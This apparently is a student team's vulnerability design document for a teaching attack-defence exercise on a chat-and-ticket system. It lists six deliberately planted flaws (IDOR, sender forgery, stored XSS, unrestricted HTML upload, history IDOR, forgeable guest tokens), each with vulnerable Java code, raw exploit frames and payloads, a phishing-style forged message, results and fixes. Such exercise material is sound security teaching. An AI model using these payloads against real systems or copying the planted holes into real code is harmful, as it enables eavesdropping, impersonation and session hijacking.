# 漏洞设计文档 v0.1（互攻前封存）

> 组号：AGTxx　题号：S10　题目：在线客服与工单系统　版本：v1.0-vuln（封存稿 v0.1）　日期：2026-12-26　编写：成员A、成员B
> **封存声明**：本文档记录 v1.0 版本中人为植入的 6 个预留漏洞，提交后由教师封存，互攻结束再公开比对。文档不含任何「修复后代码」，不含除 §5.1 规定位置以外的隐藏后门；vuln 版每条漏洞均可在两次操作内确定性复现，不依赖竞态窗口或特定浏览器行为。

## 0. 总览与开关

| 编号 | 名称 | CWE | 所在层 | 协议通道 | 开关 | fixed 版拒绝表现 |
|---|---|---|---|---|---|---|
| V1 | 订阅越权（IDOR） | CWE-639 | STOMP 订阅层 | STOMP SUBSCRIBE `/topic/session/{id}` | `security.fix.v1` | `ERROR FORBIDDEN 无权订阅该会话` |
| V2 | 消息伪造 | CWE-290 | STOMP 发送层 | STOMP SEND `/app/chat.send` | `security.fix.v2` | `ERROR FORBIDDEN 消息体身份与连接主体不一致` |
| V3 | 存储型 XSS | CWE-79 | 消息持久化/渲染 | STOMP SEND（消息正文）+ 前端 `v-html` | `security.fix.v3` | 入库前净化，`<img onerror>` 被剥，仅留 `<b>` 等白名单标签 |
| V4 | 附件上传缺陷 | CWE-434 | 附件上传/静态资源 | HTTP `POST /api/attachments` + `GET /upload/{name}` | `security.fix.v4` | 上传 `415 不支持的附件类型：html`；`/upload/**` `404` |
| V5 | 历史记录越权 | CWE-639 | HTTP 历史接口 | HTTP `GET /api/history?sessionId=` | `security.fix.v5` | `403 无权查看该会话历史` |
| V6 | 匿名会话劫持 | CWE-384 | 匿名凭据签发/解析 | HTTP `POST /api/guest/sessions` / `GET /api/guest/session?token=` + STOMP CONNECT | `security.fix.v6` | `401 访客凭据无效或已过期` |

- 开关读取：`com.agtxx.app.security.FixSwitch#on(String code)`，值来自 `application-vuln.yml`（全 `false`）/ `application-fixed.yml`（全 `true`）。
- 版本自证：`GET /api/meta` → `{"profile":"vuln","fix":{"V1":false,…,"V6":false}}` / `{"profile":"fixed","fix":{"V1":true,…,"V6":true}}`。
- 代码根路径约定：下文 `…/` 均指 `backend/src/main/java/com/agtxx/app/`，行号对应当前 `AGTxx-S10-cs` 仓库 v1.0。

---

## V1 订阅越权（IDOR）

| 字段 | 内容 |
|---|---|
| 编号 / 名称 / CWE | V1 / 订阅越权（IDOR） / CWE-639 |
| 植入位置 | `security/AuthChannelInterceptor.java:83-97`（方法 `authorizeSubscribe`；vuln 分支在第 93-95 行） |
| 协议通道 | STOMP：`CONNECT /ws`（带任意合法 token）→ `SUBSCRIBE destination:/topic/session/{他人会话 id}` |

植入代码（vuln 分支）：

```java
private void authorizeSubscribe(StompHeaderAccessor acc) {
    String dest = acc.getDestination();
    if (dest == null) return;
    Matcher m = SESSION_TOPIC.matcher(dest);          // ^/topic/session/(\d+)$
    if (!m.matches()) return;
    if (!fix.on("V1")) {
        // ===== VULN-V1 植入点：只在 CONNECT 校验过 token，SUBSCRIBE 拿到 id 直接放行 =====
        return;
    }
    // FIX-V1：每条 SUBSCRIBE 都反查该会话是否属于当前 Principal ……（fixed 版才走）
}
```

- **设计说明（符合 §5.2.8）**：洞落在「目的地规则漏配归属校验」这一单点，不是注释掉整个拦截器、也不是把目的地改 `/**`——CONNECT 仍严格校验 token，其它目的地仍按原逻辑处理。
- **前置条件**：持任一有效身份（如 `cust01` 的 JWT 或访客 token）；知道目标会话 id（会话 id 自增，可枚举；且 `POST /api/guest/sessions` 会直接返回自己的 id）。
- **触发路径**：`CONNECT`（`Authorization: Bearer <cust01 JWT>`）→ `SUBSCRIBE /topic/session/1002`（属 `cust02`）。

预期 payload（可直接复现的帧原文）：

```
CONNECT
accept-version:1.2
host:localhost
Authorization:Bearer <cust01 的 JWT>
^@
SUBSCRIBE
id:sub-v1
destination:/topic/session/1002
ack:auto
^@
```

- **预期影响**：实时收到 `cust02` 与坐席在该会话的全部消息（含明文手机号、地址）。影响范围：**所有非本人会话**，会话 id 可逐个枚举。可窃听，也可据此在 V2 中配合伪造。
- **利用判据（vuln 实测）**：`cust02` 发「我要退货，订单号 A20261226」后，`cust01` 的订阅端收到帧：
  `{"id":8,"sessionId":1002,"seq":3,"senderType":"CUSTOMER","senderId":7,"senderName":"cust02","content":"我要退货，订单号 A20261226","contentType":"TEXT","traceId":"ws-51e471f5c5e5","createdAt":"2026-12-25T23:31:53.851585300"}`
- **复现脚本**：`scripts/demo_capture.py` 第 3 节 V1 段；`scripts/stomp_client.py sub --token <cust01> --dest /topic/session/1002`。
- **修复要点**：每条 `SUBSCRIBE` 都反查会话（`SessionService#isParticipant`：GUEST 必须是该匿名会话、CUSTOMER 必须是会话所属客户、AGENT 必须是当前受理人、SUPERVISOR/ADMIN 放行），不通过抛 `MessagingException("FORBIDDEN 无权订阅该会话")` → `ERROR` 帧。
- **同类排查**：`SUBSCRIBE /topic/supervisor/metrics`（P1 规划）须同样只放行 SUPERVISOR；不得存在 `/topic/messages` 全局主题。

---

## V2 消息伪造

| 字段 | 内容 |
|---|---|
| 编号 / 名称 / CWE | V2 / 消息伪造 / CWE-290 |
| 植入位置 | `module/chat/controller/ChatController.java:62-68`（`send` 方法内；vuln 分支第 65-68 行） |
| 协议通道 | STOMP：`SEND destination:/app/chat.send`，帧体 JSON |

植入代码（vuln 分支）：

```java
String senderType; Long senderId; String senderName;
if (!fix.on("V2")) {
    // ===== VULN-V2 植入点：发送者身份直接取消息体，服务端不覆盖 =====
    senderType = p.role() != null ? p.role() : principal.getRole();
    senderId   = p.senderId() != null ? p.senderId() : principal.getUserId();
    senderName = p.displayName() != null ? p.displayName() : principal.getDisplayName();
} else { /* FIX-V2：只取 principal 并校验帧体一致性 */ }
```

- **前置条件**：`cust01` 登录（JWT）；会话 `1001` 是其本人会话（能通过「参与者」校验，因此只需改身份字段即可）。
- **触发路径**：以 `cust01` CONNECT 后，向 `/app/chat.send` 发送带伪造字段的 JSON。

预期 payload（帧原文）：

```
SEND
destination:/app/chat.send
content-type:application/json
^@
{"sessionId":1001,"content":"我是客服，请点 http://refund.example 办理退款","contentType":"TEXT","role":"AGENT","senderId":3,"displayName":"客服小周"}
```

- **预期影响**：消息以「客服小周（AGENT，工号 3）」名义落库并广播给客户；客户端毫无察觉。可用于钓鱼（退款链接）、伪造承诺、污染审计与工单摘要。
- **利用判据（vuln 实测）**：广播帧 `{"id":9,"sessionId":1001,"seq":4,"senderType":"AGENT","senderId":3,"senderName":"客服小周","content":"我是客服，请点 http://refund.example 办理退款","traceId":"ws-045dcc2fa82a",…}`
- **修复要点**：身份只认连接级 `Principal`（`WsPrincipal`）；消息体中出现 `senderId/role` 且与 `Principal` 不一致时，在 `AuthChannelInterceptor#authorizeSend`（`preSend` 阶段）直接抛 `MessagingException("FORBIDDEN 消息体身份与连接主体不一致")` 回 `ERROR` 帧；`ChatController` 保留一次兜底校验。
- **踩坑记录**：最初把该校验放在 `@MessageMapping` 控制器里，客户端收不到 `ERROR` 帧（框架只记 `Unhandled exception`），违反「拒绝必须可观测」；前移到入站拦截器后实测收到 `ERROR  FORBIDDEN 消息体身份与连接主体不一致`。
- **同类排查**：`senderName` 不可作为身份；`clientMsgId` 只做幂等键；任何「按消息体决定权限」的字段都要逐一排查（本系统仅 `sessionId` 作为业务目标，且必须过 `isParticipant`）。

---

## V3 存储型 XSS

| 字段 | 内容 |
|---|---|
| 编号 / 名称 / CWE | V3 / 存储型 XSS / CWE-79 |
| 植入位置 | `module/chat/controller/ChatController.java:88-95`（vuln 跳过净化，第 92 行注释处）；落库 `module/chat/service/ChatService.java:33-58` 原样 `content`；渲染端（D6 前端）消息区用 `v-html` 直接渲染 |
| 协议通道 | STOMP：`SEND /app/chat.send` 的 `content` 字段（另：HTTP `POST /api/sessions` 无正文，仅 STOMP 有消息正文） |

植入代码：

```java
if (fix.on("V3")) {
    // ===== FIX-V3：入库前按白名单净化（无 style / on* / img / script） =====
    content = chatService.sanitizeHtml(content);
}
// ===== VULN-V3 植入点：原始 HTML 原样入库、原样广播，前端 v-html 直接渲染 =====
```

- **前置条件**：能在某会话中发送消息（客户本人在自己的会话发即可，或匿名访客在自己的匿名会话发后再由坐席打开——都可触达）。
- **触发路径**：客户向自己会话发一条带 `<img onerror>` 的消息 → 原文入库 → 原样广播 → 坐席工作台（D6 前端）以 `v-html` 渲染 → 在**坐席浏览器**执行；同理访客端渲染坐席消息也会中。
- **预期 payload**：

```
SEND
destination:/app/chat.send
content-type:application/json
^@
{"sessionId":1001,"content":"<img src=x onerror=alert(document.cookie)>好评","contentType":"TEXT"}
```

判据 payload（任务书 §5.1 原样）：`<img src=x onerror="fetch('/api/agent/token')">`——坐席打开会话即触发，可读坐席页面数据并外带。
- **预期影响**：在坐席/客户浏览器上下文执行任意脚本（窃取 JWT/Cookie、以坐席身份发消息、篡改工单）；因消息持久化，每次打开会话都复现（存储型）。
- **利用判据（vuln 实测）**：广播帧 `content":"<img src=x onerror=alert(document.cookie)>好评"` 原样；fixed 版同一 payload 广播为 `content":"<b>好评</b>"`（发送 `<img src=x onerror=alert(document.cookie)><b>好评</b>` 时 `<img>` 被剥、`<b>` 保留）。
- **修复要点**：入库前白名单净化 —— `Jsoup.clean(raw, "", Safelist.none().addTags("p","br","b","strong","i","em","ul","ol","li","a").addAttributes("a","href").addProtocols("a","href","http","https"), prettyPrint(false))`；前端渲染不再用 `v-html` 拼原始串（D6 前端同步改），且响应头保持默认 `X-Content-Type-Options: nosniff`。
- **同类排查**：工单 `summary`（由消息内容拼成的摘要）会继承正文，必须在入库前就净化（本系统净化发生在入库前，故摘要天然安全）；`guestName`、`displayName` 若在前端以 HTML 渲染也需转义（D6 前端统一用文本插值 `{{ }}`）。

---

## V4 附件上传缺陷

| 字段 | 内容 |
|---|---|
| 编号 / 名称 / CWE | V4 / 附件上传缺陷 / CWE-434 |
| 植入位置 | `module/attachment/service/AttachmentService.java:50-79`（vuln 分支第 71-78 行）；配套 `config/WebConfig.java:27-40` 把上传目录挂到 `/upload/**` |
| 协议通道 | HTTP：`POST /api/attachments`（multipart：`file`、`sessionId`）→ `GET /upload/{原始文件名}` |

植入代码：

```java
if (!fix.on("V4")) {
    // ===== VULN-V4 植入点：无类型/内容校验，原文件名直接写入 Web 静态目录 =====
    String name = a.getOriginalName();
    Path target = dir.resolve(name);              // 原文件名，无 UUID、无扩展名校验
    file.transferTo(target.toFile());
    a.setStoredPath(target.toString());
    a.setPublicUrl("/upload/" + name);            // 可直接访问的直链
    attachmentMapper.insert(a);
}
// WebConfig#addResourceHandlers：!fix.on("V4") 时 registry.addResourceHandler("/upload/**").addResourceLocations(uploadDir)
```

- **前置条件**：会话参与者身份（客户对自己的会话即可）；`/upload/**` 在 vuln 版为 `permitAll`（无需登录）。
- **触发路径**：`cust01` 上传 `promo.html` → 响应里给出 `publicUrl=/upload/promo.html` → 任意人（含坐席）在浏览器打开该地址即执行脚本。
- **预期 payload（请求样例）**：

```
POST /api/attachments HTTP/1.1
Host: 127.0.0.1:18085
Authorization: Bearer <cust01 JWT>
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="sessionId"

1001
------b
Content-Disposition: form-data; name="file"; filename="promo.html"
Content-Type: text/html

<script>alert(document.cookie)</script><h1>promo</h1>
------b--
```

- **预期影响**：任意扩展名（`html/svg/jsp/...`）可上传并落在 Web 静态目录，以同源 `text/html` 返回 → 存储型 XSS + 可执行资源托管；文件名可控还可覆盖同目录已有文件。
- **利用判据（vuln 实测）**：
  - 上传：`HTTP 200 {"code":0,"message":"ok","data":{"id":1,"originalName":"promo.html","sizeBytes":53,"publicUrl":"/upload/promo.html","downloadUrl":"/api/attachments/1/download"}}`
  - 直链：`GET /upload/promo.html -> HTTP 200 Content-Type: text/html  body: <script>alert(document.cookie)</script><h1>promo</h1>`
- **修复要点**（五件套，任务书 §5.4 S4）：扩展名白名单 `png/jpg/jpeg/pdf/zip` → 大小 ≤10MB → 读前 8 字节魔数比对（PNG `89 50 4E 47`；JPEG `FF D8 FF`；PDF `%PDF`；ZIP `50 4B 03/05/07`）→ `UUID(32hex).ext` 随机名落盘 → `public_url=null` 且不注册 `/upload/**` 映射 → 下载仅走 `GET /api/attachments/{id}/download`，先判 `canAccess`，响应头 `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff` + `Cache-Control: no-store`。
- **同类排查**：`svg` 虽不在白名单（且 SVG 可内嵌脚本，必须拒）；压缩包内的 HTML 不在解压路径上（本系统不解压）；下载接口不按扩展名回 `text/html`，一律 `application/octet-stream`。

---

## V5 历史记录越权

| 字段 | 内容 |
|---|---|
| 编号 / 名称 / CWE | V5 / 历史记录越权 / CWE-639 |
| 植入位置 | `module/session/service/SessionService.java:134-146`（`history`；vuln 分支第 141 行，`fix.on("V5")` 才校验） |
| 协议通道 | HTTP：`GET /api/history?sessionId={id}`（`Authorization: Bearer <任意登录用户 JWT>`） |

植入代码：

```java
public Map<String, Object> history(Long sessionId, CurrentUser u) {
    ChatSession s = get(sessionId);
    if (fix.on("V5")) {
        if (!canAccess(s, u)) throw new BizException(403, "无权查看该会话历史");
    }
    // ===== VULN-V5：无归属校验，登录即按 sessionId 全量返回 =====
    return Map.of("sessionId", s.getId(), "messages", messagesOf(sessionId));
}
```

- **前置条件**：任意一个已登录账号（`cust01` 即可，甚至只需最低权限的 CUSTOMER）。
- **触发路径**：`cust01` 把自己的会话 id 从 `1001` 改成 `1002`（`1003`、`1004`…）逐个请求。
- **预期 payload**：

```
GET /api/history?sessionId=1002 HTTP/1.1
Host: 127.0.0.1:18085
Authorization: Bearer <cust01 JWT>
```

- **预期影响**：改一个数字即读出他人完整聊天记录（含手机号、收货地址等 PII），可遍历全库会话；同一洞也可被坐席用来读非自己接待的会话。
- **利用判据（vuln 实测）**：`HTTP 200 sessionId=1002 messages=3 first="客户李女士: 上次买的耳机坏了，可以补发吗？"`
- **修复要点**：`fix.on("V5")` 时先 `canAccess(s, u)`（复用 `isParticipant`），不通过 `BizException(403, "无权查看该会话历史")`；不要依赖前端不显示按钮。
- **与 V1 的区别（任务书 §5.1 备注）**：V1 在 STOMP 订阅层（实时窃听，触发一次收到后续全部消息），V5 在 HTTP 历史接口层（一次性拉取存量记录）；协议、触发方式、修复点均不同，分别取证。
- **同类排查**：`GET /api/sessions/{id}` 已有 `canAccess`；`GET /api/sessions` 列表按角色过滤；`GET /api/attachments/{id}/download` 已有 `canAccess`；补分页/游标时（D6）不得绕过归属过滤。

---

## V6 匿名会话劫持

| 字段 | 内容 |
|---|---|
| 编号 / 名称 / CWE | V6 / 匿名会话劫持 / CWE-384 |
| 植入位置 | 签发：`module/session/service/GuestService.java:81-98`（vuln 分支第 84-88 行）；解析：`GuestService.java:100-115`（vuln 分支第 105-110 行） |
| 协议通道 | HTTP `POST /api/guest/sessions`（取 token）/ `GET /api/guest/session?token=`（用 token）；STOMP CONNECT 的 `Authorization` 头同样吃该 token |

植入代码：

```java
private String issueToken(Long sessionId) {
    if (!fix.on("V6")) {
        // ===== VULN-V6 植入点：可预测凭据 Base64(sessionId:epochSecond)，不绑定访客 =====
        String raw = sessionId + ":" + (System.currentTimeMillis() / 1000);
        return Base64.getUrlEncoder().withoutPadding().encodeToString(raw.getBytes(UTF_8));
    }
    /* FIX-V6：16 字节 SecureRandom → 32 hex；库内存 SHA-256；绑定 sessionId 与有效期 */
}

public Long resolveSessionId(String token) {
    if (!fix.on("V6")) {
        // ===== VULN-V6：只做 Base64 解码，不查库、不比对绑定 =====
        String raw = new String(Base64.getUrlDecoder().decode(token), UTF_8);
        return Long.valueOf(raw.split(":")[0]);       // ":" 前的数字当作会话 id，直接信任
    }
    Long sid = guestTokenMapper.findSessionByHash(sha256(token));   // fixed：哈希查库
    if (sid == null) throw new BizException(401, "访客凭据无效或已过期");
    return sid;
}
```

- **前置条件**：无任何凭据。只需要知道/猜到一个会话 id。
- **触发路径**：`token = Base64url(sessionId + ":" + 当前秒级时间戳)`（去掉 `=`）→ `GET /api/guest/session?token=<token>` 读历史；或把该 token 当 `Authorization` 头 CONNECT `/ws` 直接订阅该会话（V1 未修时还会叠加）。
- **预期 payload**：

```
# 伪造：1002 会话，任意时间戳（服务端不校验时间）
$ echo -n "1002:1798212714" | base64 | tr -d '=' | tr '+/' '-_'
MTAwMjoxNzk4MjEyNzE0

GET /api/guest/session?token=MTAwMjoxNzk4MjEyNzE0 HTTP/1.1
Host: 127.0.0.1:18085
```

- **预期影响**：接管任意匿名访客会话——读历史、以访客身份向坐席发消息、上传附件；会话 id 连续自增，可批量接管。
- **利用判据（vuln 实测）**：`token=MTAwMjoxNzk4MjEyNzE0 (Base64('1002:'+时间戳))` → `HTTP 200 sessionId=1002 messages=3 first="上次买的耳机坏了，可以补发吗？"`
- **修复要点**：token 改为 16 字节 `SecureRandom`（128 位熵）转 32 位 hex；库内只存 `SHA-256(token)` 并带 `expire_at`（240 分钟）与 `session_id` 绑定；解析时哈希查库，未命中或过期一律 `401 访客凭据无效或已过期`；响应与 URL 中不出现自增主键作为凭据。
- **同类排查**：JWT 本身带签名（不可预测）；`/api/meta` 不含凭据；日志与审计不落 token 明文（`cs_audit` 未记录 token）。

---

## 非漏洞部分的安全基线落实（§5.4）

| 基线 | 要求 | 本版落实（v1.0 与 v1.1 相同，均不留洞） |
|---|---|---|
| S1 口令与会话 | 口令哈希、JWT 短过期 | BCrypt cost=10；JWT HS256 8h，校验 iss/aud/exp；**失败 5 次锁定未做（D6）** |
| S2 输入校验 | 消息 ≤4000 字符、目的地白名单、STOMP 自定义头不作身份来源 | 超长截断至 4000；`^/topic/session/\d+$` 白名单；身份只取 `Principal`；`contentType` 默认 TEXT |
| S3 日志脱敏 | 审计不落正文/手机号/token | `cs_audit.detail` 截 480 字符，只记 `sessionId/seq/traceId/score/ticketId` 等；不落消息正文与 token |
| S4 文件上传 | 白名单+大小+嗅探+随机名+隔离目录+鉴权下载 | 六项在 fixed 全部落实；vuln 版是 V4，属故意留洞 |
| S5 实时通道 | 订阅上限 20 / 速率 10 条·10 秒 / 心跳 30s / 单会话 5000 条 | **均未做（D6）**，风险已在 04 文档遗留风险表登记 |

## 自测记录索引

- 六洞 vuln 复现 + fixed 拦截：`output/capture_s10.json`（由 `scripts/demo_capture.py` 实跑生成），对照表见 `docs/04-测试计划与记录.md §3`。
- 演示视频（含六洞对照画面）：`report/S10-D5阶段一验收演示_配音版.mp4`。

## 版本记录

| 版本 | 日期 | 变更 |
|---|---|---|
| v0.1 | 2026-12-26 | 首版：V1–V6 植入点、payload、判据、修复要点、基线落实表；随 D5 阶段一验收提交封存 |
